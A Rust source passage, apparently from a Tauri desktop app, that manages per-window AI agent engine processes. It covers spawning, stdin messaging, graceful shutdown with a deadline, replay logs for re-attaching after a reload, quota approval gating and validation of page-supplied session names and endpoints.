//! The agent sessions: one engine process per session of a window (`Sidecars`), started by
//! `spawn` with the fence, the account and the Run's flags, fed by `send`, and ended politely
//! before it is killed (`encerrar_com_prazo`). A window that closes ends all of its agents; a
//! window that loads a new document lets go of the ones the page declared resumable and ends
//! the rest (`soltar_janela`), and the next page picks them up (`listar`, `anexar`). Split out of
//! `code_bridge.rs` in 1.6.41; several sessions per window since 1.8.0, and surviving a reload since 1.8.2.

use super::*;
use std::collections::VecDeque;
use std::sync::mpsc;
use std::time::{Duration, Instant};

/// One engine process of one session of a window. `gen` is the session's generation: the
/// stdout thread uses it to know whether it is still the live session under its key.
pub(super) struct Sidecar {
    child: Child,
    stdin: ChildStdin,
    gen: u64,
}

/// How long an engine gets to leave on its own before it is killed (1.6.29).
pub(super) const PRAZO_PARA_SAIR: std::time::Duration = std::time::Duration::from_secs(2);

/// Ends a sidecar the way a person would: ask, wait, then force (1.6.29).
///
/// `child.kill()` alone is SIGKILL on Unix (TerminateProcess on Windows): the engine got no
/// chance to run its exit path, so the Claude SDK's cleanup of the `claude` CLI it spawned
/// (`process.on("exit")`), the Codex runner's `encerrar` (which kills `codex app-server`), and a
/// running tool (`npm run dev`, `cargo test`) were skipped — orphans holding ports and locks.
/// Every engine leaves on `{"type":"exit"}` or on stdin EOF: this sends the first, closes stdin,
/// polls for `prazo`, and only then kills.
pub(super) fn encerrar_com_prazo(sc: Sidecar, prazo: std::time::Duration) {
    encerrar_varios_com_prazo(vec![sc], prazo);
}

/// The same for several at once, under ONE deadline (the app's exit must not wait 2 s each).
pub(super) fn encerrar_varios_com_prazo(varios: Vec<Sidecar>, prazo: std::time::Duration) {
    let mut filhos: Vec<Child> = varios
        .into_iter()
        .map(|sc| {
            let Sidecar { child, mut stdin, .. } = sc;
            let _ = writeln!(stdin, r#"{{"type":"exit"}}"#);
            let _ = stdin.flush();
            drop(stdin); // EOF, for an engine that only watches stdin
            child
        })
        .collect();
    let inicio = std::time::Instant::now();
    while inicio.elapsed() < prazo {
        filhos.retain_mut(|c| !matches!(c.try_wait(), Ok(Some(_))));
        if filhos.is_empty() {
            return;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    for mut c in filhos {
        let _ = c.kill();
        let _ = c.wait();
    }
}

/// Most sessions one window may hold at once (1.8.0). Each one is an engine process, and the
/// Claude runner starts a `claude` CLI of its own: a page that spawned in a loop, from a bug or
/// from a hostile script, would otherwise fill the machine. Eight is several projects working
/// at the same time, which is the point of 1.8.0, and far from what a person drives.
pub(super) const MAX_SESSOES_POR_JANELA: usize = 8;

/// The key of one agent session in `Sidecars`: the window, plus the session the page names.
///
/// Until 1.7.1 a window held ONE session, keyed by its label, so switching project in Code mode
/// had to kill the agent that was working. Since 1.8.0 the page names each session (one per
/// project) and they live side by side. An empty `sessao` is the key of before, byte for byte:
/// a page that does not know `recursos.sessoes` never sends one, and gets exactly the old
/// single-session behaviour.
///
/// The separator is U+001F (unit separator). `sessao_valida` keeps it out of any session name,
/// so no pair of (label, sessao) can collide with another.
pub(super) fn chave(label: &str, sessao: &str) -> String {
    if sessao.is_empty() {
        label.to_string()
    } else {
        format!("{label}\u{1f}{sessao}")
    }
}

/// Is this key one of `label`'s sessions (the legacy one or a named one)?
fn da_janela(chave: &str, label: &str) -> bool {
    chave == label || chave.strip_prefix(label).is_some_and(|resto| resto.starts_with('\u{1f}'))
}

/// A session name comes from the PAGE, so it is untrusted input that becomes a map key and an
/// event tag. Short, and only `[A-Za-z0-9_.:-]`: enough for "p42" or a UUID, and nothing that
/// could break the key's separator or the `_emit` string.
pub(super) fn sessao_valida(sessao: &str) -> bool {
    sessao.len() <= 64 && sessao.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | ':' | '-'))
}

/// How much of one session's output the shell keeps for a page that loads again (1.8.2). A
/// reload needs only the seconds between the old page's last event and the new page's return,
/// but a person may leave the dashboard for an admin page while the agent works. Past this the
/// oldest lines go, and `anexar` says so (`lacuna`) instead of pretending the output is whole.
pub(super) const LOG_MAX_BYTES: usize = 8 * 1024 * 1024;
/// An idle agent that no page came back for is ended after this. A working one is never ended
/// for being alone: finishing what it was asked is the point of surviving the reload.
pub(super) const OCIOSA_SEM_PAGINA: Duration = Duration::from_secs(10 * 60);
/// A session that ended while no page was attached is kept this long, so the next page can
/// still learn how it ended (the `exited` line is in its log).
pub(super) const ENCERRADA_SEM_PAGINA: Duration = Duration::from_secs(30 * 60);
/// How long a session goes without a page before the person is told natively that it needs
/// them or finished. Longer than a reload, so reloading never produces a notice.
pub(super) const AVISO_APOS: Duration = Duration::from_secs(15);

/// A native notice the shell owes the person about a session no page is watching.
#[derive(Debug, Clone, PartialEq)]
pub(super) enum Aviso {
    /// A gate or a Run stop has waited `AVISO_APOS` for a page that is not there.
    Esperando(String),
    /// The turn ended while no page was attached.
    Terminou(String),
}

/// Acknowledgments belong to a single generation and never enter the replay log.
struct PendingApproval {
    ticket: String,
    plan: bool,
    reply: mpsc::Sender<String>,
}

/// What the shell keeps of one session so that a page loading again can pick it up (1.8.2).
///
/// Until this, a new document in the window killed its agents (1.6.11): nothing could re-attach,
/// so a session the page could no longer see was an agent with no owner. The owner asked on
/// 26/09/2026 that a reload stop nothing. The engine process already outlives the page; what did
/// not was the page's view of it. This is that view, kept where the process is:
///
/// - every line the engine printed, **numbered** (`seq`), in a bounded log. The page records the
///   last number it handled and asks for what came after, so a line eval'd into a document that
///   was already going away is not lost, and a line it already had is not handled twice;
/// - whether a turn is in flight (`ocupado`) and which gate or Run stop is still unanswered
///   (`abertos`), for a page that comes back with nothing of its own (no `sessionStorage`);
/// - whether a page is attached (`anexada`). Detached, lines are logged and not eval'd: the
///   next document is some page that did not ask for them.
pub(super) struct Registro {
    gen: u64,
    observation_id: String,
    /// The page promised, at spawn, to re-attach after a reload. Without it a new document ends
    /// the session, as before 1.8.2: an old page never comes back for it.
    retomavel: bool,
    /// What the page needs to serve the session again with nothing of its own: the project, its
    /// name, the folder, the engine and the last confirmed approval mode.
    info: serde_json::Value,
    pending_approval: Option<PendingApproval>,
    /// Keep the process's original directory even if a link is later redirected.
    folder: Option<PathBuf>,
    /// A second runner may become ready before this one acknowledges its new turn.
    quota_committing: bool,
    /// Only a guard against racing a change. The runner must confirm the actual policy.
    quota_choice: Option<String>,
    seq: u64,
    log: VecDeque<(u64, String)>,
    bytes: usize,
    anexada: bool,
    solta_desde: Option<Instant>,
    ocupado: bool,
    abertos: Vec<(String, String, Instant)>,
    encerrada: bool,
    avisou_espera: bool,
}

impl Registro {
    fn novo(gen: u64, retomavel: bool, info: serde_json::Value) -> Self {
        let folder = info["pasta"].as_str().and_then(|path| std::fs::canonicalize(path).ok());
        Registro {
            gen,
            observation_id: uuid::Uuid::new_v4().to_string(),
            retomavel,
            info,
            pending_approval: None,
            folder,
            quota_committing: false,
            quota_choice: None,
            seq: 0,
            log: VecDeque::new(),
            bytes: 0,
            anexada: true,
            solta_desde: None,
            ocupado: false,
            abertos: Vec::new(),
            encerrada: false,
            avisou_espera: false,
        }
    }

    fn rotulo(&self) -> String {
        self.info.get("rotulo").and_then(|r| r.as_str()).unwrap_or_default().to_string()
    }

    /// Consume private replies, including stale ones, without advancing the replay cursor.
    fn approval_reply(&mut self, line: &str) -> bool {
        if !line.contains("__approval_applied") {
            return false;
        }
        let Ok(v) = serde_json::from_str::<serde_json::Value>(line) else { return false };
        if v["type"] != "__approval_applied" {
            return false;
        }
        let Some(level @ ("auto" | "edit" | "manual")) = v["level"].as_str() else { return true };
        if let Some(pending) = self.pending_approval.take_if(|p| v["ticket"] == p.ticket) {
            // Keep the separate Plan fence on a bare reload.
            self.info["aprovacao"] = if pending.plan && level == "manual" { "plan" } else { level }.into();
            let _ = pending.reply.send(level.to_owned());
        }
        true
    }

    /// One line the engine printed: numbered, logged, and read for the state a bare page needs.
    /// Returns its number, and the notice it deserves when no page is attached.
    fn anotar_saida(&mut self, linha: &str) -> (u64, Option<Aviso>) {
        self.seq += 1;
        let v: Option<serde_json::Value> = serde_json::from_str(linha).ok();
        let tipo = v.as_ref().and_then(|v| v.get("type")).and_then(|t| t.as_str()).unwrap_or_default();
        let mut aviso = None;
        if matches!(tipo, "quota_started" | "quota_refused" | "exited" | "turn_done" | "error") {
            self.quota_committing = false;
        }
        match tipo {
            "gate_request" | "stop_request" => {
                self.ocupado = true;
                if let Some(id) = v.as_ref().and_then(|v| v.get("id")).and_then(|i| i.as_str()) {
                    self.abertos.retain(|(i, _, _)| i != id);
                    self.abertos.push((id.to_string(), linha.to_string(), Instant::now()));
                }
            }
            // A closed turn has nothing left open: the engine answered or gave up on each gate.
            "turn_done" | "error" => {
                self.ocupado = false;
                self.abertos.clear();
                if tipo == "turn_done" && !self.anexada && self.solta_desde.is_some_and(|t| t.elapsed() >= AVISO_APOS) {
                    aviso = Some(Aviso::Terminou(self.rotulo()));
                }
            }
            "exited" => {
                self.ocupado = false;
                self.abertos.clear();
                self.encerrada = true;
            }
            // Output of a turn in flight. `model` (announced at start), `usage` and `warn` say
            // nothing about whether one is.
            "text" | "tool_call" | "tool_result" | "quota_started" => self.ocupado = true,
            _ => {}
        }
        self.bytes += linha.len();
        self.log.push_back((self.seq, linha.to_string()));
        while self.bytes > LOG_MAX_BYTES && self.log.len() > 1 {
            if let Some((_, velha)) = self.log.pop_front() {
                self.bytes -= velha.len();
            }
        }
        (self.seq, aviso)
    }

    /// One line the page sent: a message starts a turn, a decision closes its gate or stop.
    fn anotar_entrada(&mut self, linha: &str) {
        let Ok(v) = serde_json::from_str::<serde_json::Value>(linha) else {
            return;
        };
        if v.get("type").and_then(|t| t.as_str()) == Some("user") {
            self.ocupado = true;
        }
        if let (Some(id), Some(_)) = (v.get("id").and_then(|i| i.as_str()), v.get("decision")) {
            self.abertos.retain(|(i, _, _)| i != id);
        }
    }

    /// The lines after `desde`, and whether some of them are gone (`lacuna`): the log dropped
    /// lines the page never had.
    fn depois_de(&self, desde: u64) -> (Vec<(u64, String)>, bool) {
        let eventos: Vec<(u64, String)> = self.log.iter().filter(|(s, _)| *s > desde).cloned().collect();
        let primeiro = self.log.front().map(|(s, _)| *s).unwrap_or(self.seq + 1);
        (eventos, desde < self.seq && primeiro > desde + 1)
    }

    /// The session as `listar` shows it.
    fn como_json(&self, sessao: &str) -> serde_json::Value {
        let abertos: Vec<serde_json::Value> = self
            .abertos
            .iter()
            .filter_map(|(_, l, _)| serde_json::from_str(l).ok())
            .collect();
        serde_json::json!({
            "sessao": sessao,
            "seq": self.seq,
            "ocupado": self.ocupado,
            "encerrada": self.encerrada,
            "anexada": self.anexada,
            "abertos": abertos,
            "info": self.info,
        })
    }
}

/// What `anexar` gives the page that takes a session back (1.8.2).
#[derive(Debug)]
pub(super) struct Retomada {
    /// The lines after the page's `desde`, in order, to be eval'd through `_emit`.
    pub(super) eventos: Vec<(u64, String)>,
    /// The number of the last line.
    pub(super) ate: u64,
    /// Some lines after `desde` were dropped from the log.
    pub(super) lacuna: bool,
    /// The session had ended: the page learned it now, and the shell forgot it.
    pub(super) encerrada: bool,
}

/// The name part of a key (`chave`), for `listar`.
fn sessao_da_chave<'a>(chave: &'a str, label: &str) -> Option<&'a str> {
    chave.strip_prefix(label).and_then(|r| r.strip_prefix('\u{1f}'))
}

/// Registro de sidecars por sessão de janela (`chave`) — em Tauri managed state.
/// Cada entrada fica em `Option<Sidecar>` para que `send_line` consiga TIRAR
/// o sidecar do mapa sob o lock, escrever no stdin FORA do lock (o pipe pode
/// bloquear se o anna estiver ocupado), e devolver a entrada no lock de novo.
///
/// `regs` is the page's view of each session (`Registro`, 1.8.2), in its own map on purpose:
/// `send_line` takes the `Sidecar` out of `map` while it writes, and the stdout thread must be
/// able to log a line during that write. The two locks are never held at once.
#[derive(Default)]
pub struct Sidecars {
    map: Mutex<HashMap<String, Option<Sidecar>>>,
    pub(super) quota: quota::Ledger,
    next_gen: AtomicU64,
    regs: Mutex<HashMap<String, Registro>>,
}

impl Sidecars {
    pub(super) fn expect_quota_approval(&self, key: &str, choice: &serde_json::Value) {
        if let Ok(mut regs) = self.regs.lock() {
            if let Some(session) = regs.get_mut(key).filter(|r| r.info["motor"] == "claude") {
                session.quota_choice = Some(match choice.as_str() {
                    Some(level @ ("manual" | "edit" | "auto")) => level.to_owned(),
                    _ => String::new(),
                });
            }
        }
    }

    pub(super) fn quota_approval(&self, key: &str, gen: u64) -> Option<String> {
        let regs = self.regs.lock().ok()?;
        let session = regs.get(key).filter(|r| r.gen == gen && !r.encerrada)?;
        // The live approval bridge updates session metadata only on a runner reply.
        // No offer may use the launch value while a different choice is in flight.
        let confirmed = session.info["aprovacao"].as_str()?;
        if session.quota_choice.as_deref().is_some_and(|level| level != confirmed) {
            return None;
        }
        Some(confirmed.to_owned())
    }

    pub(super) fn idle_for_quota(&self, key: &str, gen: u64) -> bool {
        self.regs.lock().is_ok_and(|regs| Self::can_continue(&regs, key, gen))
    }

    fn can_continue(regs: &HashMap<String, Registro>, key: &str, gen: u64) -> bool {
        let Some(session) = regs.get(key) else { return false };
        let Some(folder) = session.folder.as_ref() else { return false };
        // Include this session and all live processes in other windows, even during
        // reload. If a busy process's folder is unknown, keep continuation manual.
        session.gen == gen && session.retomavel && session.anexada && !session.encerrada
            && !regs.values().any(|other| {
                !other.encerrada && (other.ocupado || other.quota_committing || !other.abertos.is_empty())
                    && other.folder.as_ref().is_none_or(|path| path == folder)
            })
    }

    pub(super) fn send_quota_commit(&self, key: &str, gen: u64, line: &str) -> bool {
        self.send_turn(key, line, Some(gen))
    }

    // Reserve the folder before writing to the pipe. Manual input can always
    // start work. Automatic input must find the folder idle under this same lock.
    fn send_turn(&self, key: &str, line: &str, quota_gen: Option<u64>) -> bool {
        let (gen, seq, busy) = {
            let Ok(mut regs) = self.regs.lock() else { return false };
            if quota_gen.is_some_and(|gen| !Self::can_continue(&regs, key, gen)) {
                return false;
            }
            let Some(session) = regs.get_mut(key) else { return false };
            let busy = session.ocupado;
            if quota_gen.is_some() {
                session.quota_committing = true;
            } else {
                session.ocupado = true;
            }
            (session.gen, session.seq, busy)
        };
        if self.write_line(key, line, Some(gen)) {
            return true;
        }
        if let Ok(mut regs) = self.regs.lock() {
            if let Some(session) = regs.get_mut(key).filter(|s| s.gen == gen) {
                if quota_gen.is_some() {
                    session.quota_committing = false;
                } else if session.seq == seq {
                    session.ocupado = busy;
                }
            }
        }
        false
    }

    /// Ends ONE session (the page's "Parar", "Novo chat", a new engine for that project).
    pub(super) fn kill_sessao(&self, chave: &str) {
        // Remove sob o lock, mas mata/espera FORA dele — child.wait() pode bloquear
        // e seguraria o Mutex global (send/insert de outras janelas travariam).
        let sc = self
            .map
            .lock()
            .ok()
            .and_then(|mut m| m.remove(chave))
            .and_then(|opt| opt);
        if let Ok(mut regs) = self.regs.lock() {
            regs.remove(chave);
        }
        // Off the calling thread: this runs on "Parar" on the UI thread, and the engine gets up
        // to PRAZO_PARA_SAIR to leave on its own.
        if let Some(sc) = sc {
            std::thread::spawn(move || encerrar_com_prazo(sc, PRAZO_PARA_SAIR));
        }
    }

    /// Ends EVERY session of one window: it closed. (A new document in it is `soltar_janela`.)
    pub fn kill_one(&self, label: &str) {
        if let Ok(mut regs) = self.regs.lock() {
            regs.retain(|k, _| !da_janela(k, label));
        }
        self.matar_da_janela(label, |_| true);
        self.quota.stop_window(label);
    }

    /// Removes and ends the sessions of `label` that `alvo` picks, off the calling thread.
    fn matar_da_janela(&self, label: &str, alvo: impl Fn(&str) -> bool) {
        let varios: Vec<Sidecar> = self
            .map
            .lock()
            .ok()
            .map(|mut m| {
                let chaves: Vec<String> =
                    m.keys().filter(|k| da_janela(k, label) && alvo(k)).cloned().collect();
                chaves.into_iter().filter_map(|k| m.remove(&k).flatten()).collect()
            })
            .unwrap_or_default();
        if !varios.is_empty() {
            std::thread::spawn(move || encerrar_varios_com_prazo(varios, PRAZO_PARA_SAIR));
        }
    }

    /// A new document started in window `label` (reload, a link, a redirect) (1.8.2).
    ///
    /// The sessions the page declared resumable are let go of, not ended: they keep working,
    /// their lines go to the log instead of into whatever page loads next, and the next page of
    /// this window that knows them picks them up (`anexar`). Every other session of the window
    /// ends, as every one did before 1.8.2 — a page that did not declare it would re-attach
    /// never comes back for its agent. Returns how many were let go of.
    pub fn soltar_janela(&self, label: &str) -> usize {
        let agora = Instant::now();
        let mut retomaveis: Vec<String> = Vec::new();
        if let Ok(mut regs) = self.regs.lock() {
            regs.retain(|k, r| {
                if !da_janela(k, label) {
                    return true;
                }
                if r.retomavel {
                    if r.anexada {
                        r.anexada = false;
                        r.solta_desde = Some(agora);
                        r.avisou_espera = false;
                    }
                    retomaveis.push(k.clone());
                    true
                } else {
                    false
                }
            });
        }
        self.matar_da_janela(label, |k| !retomaveis.iter().any(|r| r == k));
        retomaveis.len()
    }

    /// Project directly from the live process records. A summary never needs the
    /// session key, the resume snapshot, an attachment or the contents of a gate.
    pub(super) fn session_summaries(&self, owner_window: &str) -> Option<serde_json::Value> {
        let records = self.regs.lock().ok()?;
        let observed = time::OffsetDateTime::now_utc()
            .format(&time::format_description::well_known::Rfc3339)
            .ok()?;
        let mut live: Vec<_> = records.iter()
            .filter(|(key, record)| da_janela(key, owner_window) && !record.encerrada)
            .map(|(_, record)| record)
            .collect();
        live.sort_by_key(|record| record.gen);
        let sessions: Vec<_> = live.into_iter().map(|record| {
            let status = if !record.abertos.is_empty() { "waiting" } else if record.ocupado { "running" } else { "idle" };
            serde_json::json!({ "id": record.observation_id, "status": status })
        }).collect();
        Some(serde_json::json!({ "source": "desktop", "observed_at": observed, "sessions": sessions }))
    }

    /// The resumable sessions of window `label`, for the page that just loaded in it.
    pub(super) fn listar(&self, label: &str) -> Vec<serde_json::Value> {
        let Ok(regs) = self.regs.lock() else {
            return Vec::new();
        };
        let mut lista: Vec<(u64, serde_json::Value)> = regs
            .iter()
            .filter(|(_, r)| r.retomavel)
            .filter_map(|(k, r)| sessao_da_chave(k, label).map(|s| (r.gen, r.como_json(s))))
            .collect();
        lista.sort_by_key(|(gen, _)| *gen);
        lista.into_iter().map(|(_, v)| v).collect()
    }

    /// The page of window `label` takes session `sessao` back from line `desde` on. A session
    /// that had already ended is forgotten here: this was the page learning it. `None`: no such
    /// session in this window.
    pub(super) fn anexar(&self, label: &str, sessao: &str, desde: u64) -> Option<Retomada> {
        let k = chave(label, sessao);
        let mut regs = self.regs.lock().ok()?;
        let r = regs.get_mut(&k)?;
        let (eventos, lacuna) = r.depois_de(desde);
        r.anexada = true;
        r.solta_desde = None;
        r.avisou_espera = false;
        let (ate, encerrada) = (r.seq, r.encerrada);
        if encerrada {
            regs.remove(&k);
        }
        Some(Retomada { eventos, ate, lacuna, encerrada })
    }

    /// Only a local Claude session needs an acknowledgment. Other engines keep their
    /// ordinary send path. Replace a superseded request instead of queuing stale replies.
    fn request_approval(&self, key: &str, level: &serde_json::Value) -> Result<Option<mpsc::Receiver<String>>, ()> {
        let ticket = uuid::Uuid::new_v4().to_string();
        let (tx, rx) = mpsc::channel();
        let gen = {
            let mut regs = self.regs.lock().map_err(|_| ())?;
            let r = regs.get_mut(key).ok_or(())?;
            if r.info["motor"] != "claude" {
                return Ok(None);
            }
            if !r.anexada || r.encerrada {
                return Err(());
            }
            r.pending_approval = Some(PendingApproval { ticket: ticket.clone(), plan: level == "plan", reply: tx });
            r.gen
        };
        // Forward only the level. A caller cannot supply a native ticket or answer a gate here.
        let line = serde_json::json!({"type":"approval", "level":level, "ticket":ticket});
        if !self.write_line(key, &line.to_string(), Some(gen)) {
            return Err(());
        }
        Ok(Some(rx))
    }

    /// Log public output from this generation. Private acknowledgments and stale output
    /// never reach the page or its replay log.
    pub(super) fn anotar_saida(&self, chave: &str, gen: u64, linha: &str) -> Option<(u64, bool, Option<Aviso>)> {
        let mut regs = self.regs.lock().ok()?;
        let r = regs.get_mut(chave).filter(|r| r.gen == gen)?;
        if r.approval_reply(linha) {
            return None;
        }
        let (seq, aviso) = r.anotar_saida(linha);
        Some((seq, r.anexada, aviso))
    }

    /// The session ended on its own: its `exited` line is logged like any other. With a page
    /// attached the page receives it now and the session is forgotten; without one it is kept
    /// (`ENCERRADA_SEM_PAGINA`) for the next page to learn how it ended.
    pub(super) fn anotar_fim(&self, chave: &str, gen: u64, linha: &str) -> Option<(u64, bool)> {
        let mut regs = self.regs.lock().ok()?;
        let r = regs.get_mut(chave).filter(|r| r.gen == gen)?;
        let (seq, _) = r.anotar_saida(linha);
        let anexada = r.anexada;
        if anexada {
            regs.remove(chave);
        }
        Some((seq, anexada))
    }

    /// A line the page sent to session `chave`.
    pub(super) fn anotar_entrada(&self, chave: &str, linha: &str) {
        if let Ok(mut regs) = self.regs.lock() {
            if let Some(r) = regs.get_mut(chave) {
                r.anotar_entrada(linha);
            }
        }
    }

    /// The periodic pass over the sessions no page is watching (1.8.2): the notices they owe,
    /// the idle ones nobody came back for (ended), and the ended ones nobody learned about
    /// (forgotten). Returns the notices; the ending happens here, off the lock.
    pub(super) fn varrer(&self) -> Vec<Aviso> {
        let mut avisos = Vec::new();
        let mut ociosas: Vec<String> = Vec::new();
        if let Ok(mut regs) = self.regs.lock() {
            regs.retain(|k, r| {
                let Some(desde) = r.solta_desde.filter(|_| !r.anexada) else {
                    return true;
                };
                if r.encerrada {
                    return desde.elapsed() < ENCERRADA_SEM_PAGINA;
                }
                if !r.ocupado && r.abertos.is_empty() && desde.elapsed() >= OCIOSA_SEM_PAGINA {
                    ociosas.push(k.clone());
                    return false;
                }
                if !r.avisou_espera && r.abertos.iter().any(|(_, _, t)| t.elapsed() >= AVISO_APOS) && desde.elapsed() >= AVISO_APOS {
                    r.avisou_espera = true;
                    avisos.push(Aviso::Esperando(r.rotulo()));
                }
                true
            });
        }
        if !ociosas.is_empty() {
            let varios: Vec<Sidecar> = self
                .map
                .lock()
                .ok()
                .map(|mut m| ociosas.iter().filter_map(|k| m.remove(k).flatten()).collect())
                .unwrap_or_default();
            if !varios.is_empty() {
                std::thread::spawn(move || encerrar_varios_com_prazo(varios, PRAZO_PARA_SAIR));
            }
        }
        avisos
    }

    /// How many sessions this window holds (the ones being created included).
    pub(super) fn sessoes_da_janela(&self, label: &str) -> usize {
        self.map.lock().map(|m| m.keys().filter(|k| da_janela(k, label)).count()).unwrap_or(0)
    }

    /// Is `chave` a session that exists right now (running or being created)?
    pub(super) fn existe(&self, chave: &str) -> bool {
        self.map.lock().map(|m| m.contains_key(chave)).unwrap_or(false)
    }

    /// May session `chave` start in window `label`? A respawn (the key exists) always may,
    /// because it replaces the one it had; only a NEW session counts against
    /// `MAX_SESSOES_POR_JANELA`.
    pub(super) fn cabe(&self, label: &str, chave: &str) -> bool {
        self.existe(chave) || self.sessoes_da_janela(label) < MAX_SESSOES_POR_JANELA
    }

    /// Há sessão do Code viva nesta janela? (qualquer uma, desde 1.8.0)
    ///
    /// Existe para o guard de fechamento (`decidir_fechar`): fechar com `anna` no ar
    /// perde a sessão **e** deixa o processo órfão. Medido em 20/08/2026 nesta máquina:
    /// **dois** `anna` vivos e um `shvia-desktop` zumbi desde 06/08 — órfão não é
    /// hipótese, é o estado atual.
    ///
    /// `Some(None)` no mapa é sessão em criação (o slot é reservado antes do spawn), e
    /// conta como viva de propósito: perguntar de graça é barato, fechar por cima de um
    /// spawn em curso deixa exatamente o órfão que este guard existe para evitar.
    pub fn tem_sessao(&self, label: &str) -> bool {
        self.sessoes_da_janela(label) > 0
    }

    pub(crate) fn begin_code_waits(&self, cache: Option<PathBuf>, data: Option<PathBuf>, temp: &std::path::Path) {
        self.quota.begin_process(cache, data, temp);
    }

    /// Stop all agent processes on application exit.
    pub fn kill_all(&self) {
        // Only a normal app exit hands outstanding waits to the next launch.
        // Closing one window instead revokes its waits in kill_one.
        self.quota.prepare_restart();
        if let Ok(mut regs) = self.regs.lock() {
            regs.clear();
        }
        let drained: Vec<Sidecar> = self
            .map
            .lock()
            .ok()
            .map(|mut m| {
                m.drain()
                    .filter_map(|(_, opt)| opt)
                    .collect()
            })
            .unwrap_or_default();
        // At app exit, synchronously: a thread would die with the process. One shared
        // deadline for all of them.
        encerrar_varios_com_prazo(drained, PRAZO_PARA_SAIR);
    }

    /// Registra o sidecar da sessão (nova geração), matando o anterior da MESMA chave
    /// (respawn). Devolve a geração desta sessão.
    // Unix only: its callers are the `/bin/sh` test modules below, which are `#[cfg(unix)]`; on Windows it
    // would be dead code, and `-D warnings` refuses that (found by the windows jobs, 1.12.4).
    #[cfg(all(test, unix))]
    fn insert(&self, chave: String, child: Child, stdin: ChildStdin) -> u64 {
        self.insert_com(chave, child, stdin, false, serde_json::json!({}))
    }

    /// `insert`, with what the page declared at spawn: whether it re-attaches after a reload, and
    /// what a bare page needs to serve the session again. The `Registro` is created here, before
    /// the stdout thread exists, so the engine's first line always has somewhere to go.
    fn insert_com(&self, chave: String, child: Child, stdin: ChildStdin, retomavel: bool, info: serde_json::Value) -> u64 {
        let gen = self.next_gen.fetch_add(1, Ordering::Relaxed) + 1;
        let record = Registro::novo(gen, retomavel, info);
        if let Ok(mut regs) = self.regs.lock() {
            regs.insert(chave.clone(), record);
        }
        let old = self.map.lock().ok().and_then(|mut m| {
            m.insert(
                chave,
                Some(Sidecar {
                    child,
                    stdin,
                    gen,
                }),
            )
        });
        if let Some(Some(old)) = old {
            std::thread::spawn(move || encerrar_com_prazo(old, PRAZO_PARA_SAIR));
        }
        gen
    }

    /// Colhe o sidecar desta geração e devolve o **código de saída** dele.
    ///
    /// `None` = esta geração já não é a sessão viva (respawn ou kill), e nesse caso o
    /// chamador não deve sinalizar nada — é a mesma guarda que o `is_current` fazia.
    /// `Some(None)` = era a sessão viva, mas o código não pôde ser lido.
    ///
    /// 🔴 Existe porque o `exited` era mudo. A ponte descobria a morte pelo stdout
    /// fechando e emitia `{type:'exited'}` sem mais nada — o que serve enquanto todo
    /// motor morre por um motivo só. O `codex-runner` morre por DOIS: acabou, ou
    /// recusou subir porque o sandbox não segurou. Sem o código, a tela conta os dois
    /// como a mesma coisa, e o segundo é justamente o que o usuário precisa ler.
    ///
    /// Remove sob o lock e espera FORA dele, pela mesma razão do `kill_sessao`:
    /// `wait()` pode bloquear e seguraria o Mutex global.
    fn colher(&self, chave: &str, gen: u64) -> Option<Option<i32>> {
        let sc = {
            let mut m = self.map.lock().ok()?;
            match m.get(chave).and_then(|opt| opt.as_ref()) {
                Some(sc) if sc.gen == gen => m.remove(chave).and_then(|opt| opt),
                _ => return None,
            }
        };
        let mut sc = sc?;
        Some(sc.child.wait().ok().and_then(|st| st.code()))
    }

    /// Escreve uma linha no stdin do sidecar da sessão (mensagem ou decisão).
    /// `false` = não havia sessão viva ou a escrita falhou (o host então sabe que
    /// a decisão/mensagem caiu, em vez de assumir ok).
    ///
    /// Importante: o `writeln!+flush` acontece FORA do Mutex global — se o pipe
    /// do anna encher (tool longa, gate bloqueante), só esta chamada trava;
    /// outras janelas e o spawn/kill continuam funcionando.
    pub(super) fn send_line(&self, chave: &str, line: &str) -> bool {
        self.write_line(chave, line, None)
    }

    fn write_line(&self, chave: &str, line: &str, expected_gen: Option<u64>) -> bool {
        let mut sidecar = match self.map.lock() {
            Ok(mut map) => match map.get_mut(chave) {
                Some(slot) if expected_gen.is_none_or(|gen| slot.as_ref().is_some_and(|s| s.gen == gen)) => slot.take(),
                _ => None,
            },
            Err(_) => None,
        };
        let Some(mut sc) = sidecar.take() else {
            return false;
        };
        let ok = writeln!(sc.stdin, "{line}").and_then(|_| sc.stdin.flush()).is_ok();
        if let Ok(mut map) = self.map.lock() {
            if let Some(slot) = map.get_mut(chave).filter(|slot| slot.is_none()) {
                *slot = Some(sc);
            }
            // Se a janela foi removida entre os dois locks, recria sem gravar
            // de volta (a sessão está morta). Sem leak: o Child morre no drop.
        }
        ok
    }
}

/// Validate the page-supplied engine endpoint against the same full origin as the bridge.
/// Engine credentials still require HTTPS, including on loopback.
pub(super) fn url_do_servidor(url: &str) -> bool {
    match url.parse::<tauri::Url>() {
        Ok(u) => u.scheme() == "https" && crate::is_server_origin(&u),
        Err(_) => false,
    }
}

/// The Run's flags for the Claude runner (RUN-20260910, B3), from the `autonomy` object
/// the page sends in `spawn`: `{stopByHost: bool, maxIterations: n, maxCostUsd: x}`.
///
/// Absent object → no flag, and the runner behaves as before 1.5.0: it never emits
/// `stop_request` and sets no cap. Presence, not a version number, is the gate — the
/// `recursos.run` flag in the shim is how the page learns this shell knows the field.
///
/// A value that is not a positive number is DROPPED, never coerced: a cap of 0 would end
/// every turn before it started, and the runner refuses it the same way (`parada.mjs`).
/// Two guards agreeing is not redundancy here — the flag crosses a process boundary, and
/// each side reads its own input.
pub(super) fn argumentos_da_run(autonomy: Option<&serde_json::Value>) -> Vec<String> {
    let mut args: Vec<String> = Vec::new();
    let Some(a) = autonomy.filter(|a| a.is_object()) else {
        return args;
    };
    if a.get("stopByHost").and_then(|x| x.as_bool()).unwrap_or(false) {
        args.push("--parada".into());
        args.push("host".into());
    }
    if let Some(n) = a
        .get("maxIterations")
        .and_then(|x| x.as_f64())
        .filter(|n| n.is_finite() && *n >= 1.0)
    {
        args.push("--teto-iteracoes".into());
        args.push((n.floor() as u64).to_string());
    }
    if let Some(c) = a
        .get("maxCostUsd")
        .and_then(|x| x.as_f64())
        .filter(|c| c.is_finite() && *c > 0.0)
    {
        args.push("--teto-custo".into());
        args.push(format!("{c}"));
    }
    args
}

/// The session a `spawn`/`send`/`kill` names, from the page's `sessao` field. `Ok("")` = none
/// (the single session of before 1.8.0); `Err` = a name `sessao_valida` refuses.
pub(super) fn sessao_do_pedido(v: &serde_json::Value) -> Result<String, ()> {
